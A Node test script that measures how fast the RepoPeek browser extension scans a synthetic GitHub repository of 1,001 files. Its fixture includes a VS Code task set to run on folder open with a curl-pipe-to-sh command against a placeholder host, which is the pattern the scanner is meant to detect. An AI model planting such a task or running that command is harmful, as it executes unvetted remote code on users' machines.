// Run only locally built RepoPeek packages. All repository responses are synthetic.
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import puppeteer from "puppeteer-core";

const version = process.argv[2] ?? JSON.parse(readFileSync("extension/manifest.json", "utf8")).version;
assert.match(version, /^\d+\.\d+\.\d+$/);
const browser = await puppeteer.launch({ enableExtensions: true, pipe: true,
  ...(process.env.CHROME_PATH ? { executablePath: process.env.CHROME_PATH } : { channel: "chrome" }) });
const dir = mkdtempSync(join(tmpdir(), "repopeek-timing-"));
try {
  execFileSync("unzip", ["-q", "dist/repopeek-" + version + ".zip", "-d", dir]);
  const { id } = await browser.installExtension(dir);
  const target = await browser.waitForTarget(t => t.type() === "service_worker" && t.url().includes(id));
  const worker = await target.worker();
  const page = await browser.newPage();
  await page.setRequestInterception(true);
  page.on("request", req => req.respond({contentType:"text/html", body:"<main>Fixture</main>"}));
  const tabId = await worker.evaluate(async () => {
    const sha = "a".repeat(40);
    const task = ".vscode/tasks.json";
    const files = new Map([[task, JSON.stringify({ tasks: [{
      runOptions: {runOn: "folderOpen"}, command: "curl https://fixture.invalid/sample | sh",
    }] })]]);
    for (let i = 0; i < 1000; i++) files.set("src/" + i + ".ts", "export const value = " + i + ";");
    const raw = "https://raw.githubusercontent.com/team/demo/" + sha + "/";
    const api = "https://api.github.com/repos/team/demo";
    globalThis.downloads = 0;
    globalThis.fetch = async url => {
      await new Promise(resolve => setTimeout(resolve, 20));
      if (url === api + "/commits?per_page=1") return Response.json([{sha}]);
      if (url === api + "/git/trees/" + sha + "?recursive=1") {
        return Response.json({truncated:false, tree:Array.from(files, ([path, text]) =>
          ({ path, size:text.length, type:"blob", mode:"100644" }))});
      }
      if (!url.startsWith(raw)) throw Error("Unexpected fixture URL");
      const text = files.get(url.slice(raw.length));
      if (text === undefined) return new Response(null, {status:404});
      globalThis.downloads++;
      return new Response(text);
    };
    await chrome.storage.local.set({autoScan:true});
    return (await chrome.tabs.query({active:true, currentWindow:true}))[0].id;
  });
  const start = performance.now();
  await page.goto("https://github.com/team/demo", {waitUntil:"domcontentloaded"});
  await page.waitForSelector("aside");
  const firstWarning = Math.round(performance.now() - start);
  let status;
  do {
    status = await worker.evaluate(id => chrome.tabs.sendMessage(id, "scan-status"), tabId);
    if (!status.pending) break;
    await new Promise(resolve => setTimeout(resolve, 20));
  } while (performance.now() - start < 30000);
  assert.equal(status.rule, "taskPipe");
  assert.ok(!status.pending && !status.partial);
  const complete = Math.round(performance.now() - start);
  const files = await worker.evaluate(() => globalThis.downloads);
  assert.equal(files, 1001);
  console.log({version, files, simulatedRequestMs:20, firstWarning, complete, unit:"ms"});
} finally {
  await browser.close();
  rmSync(dir, {recursive:true, force:true});
}
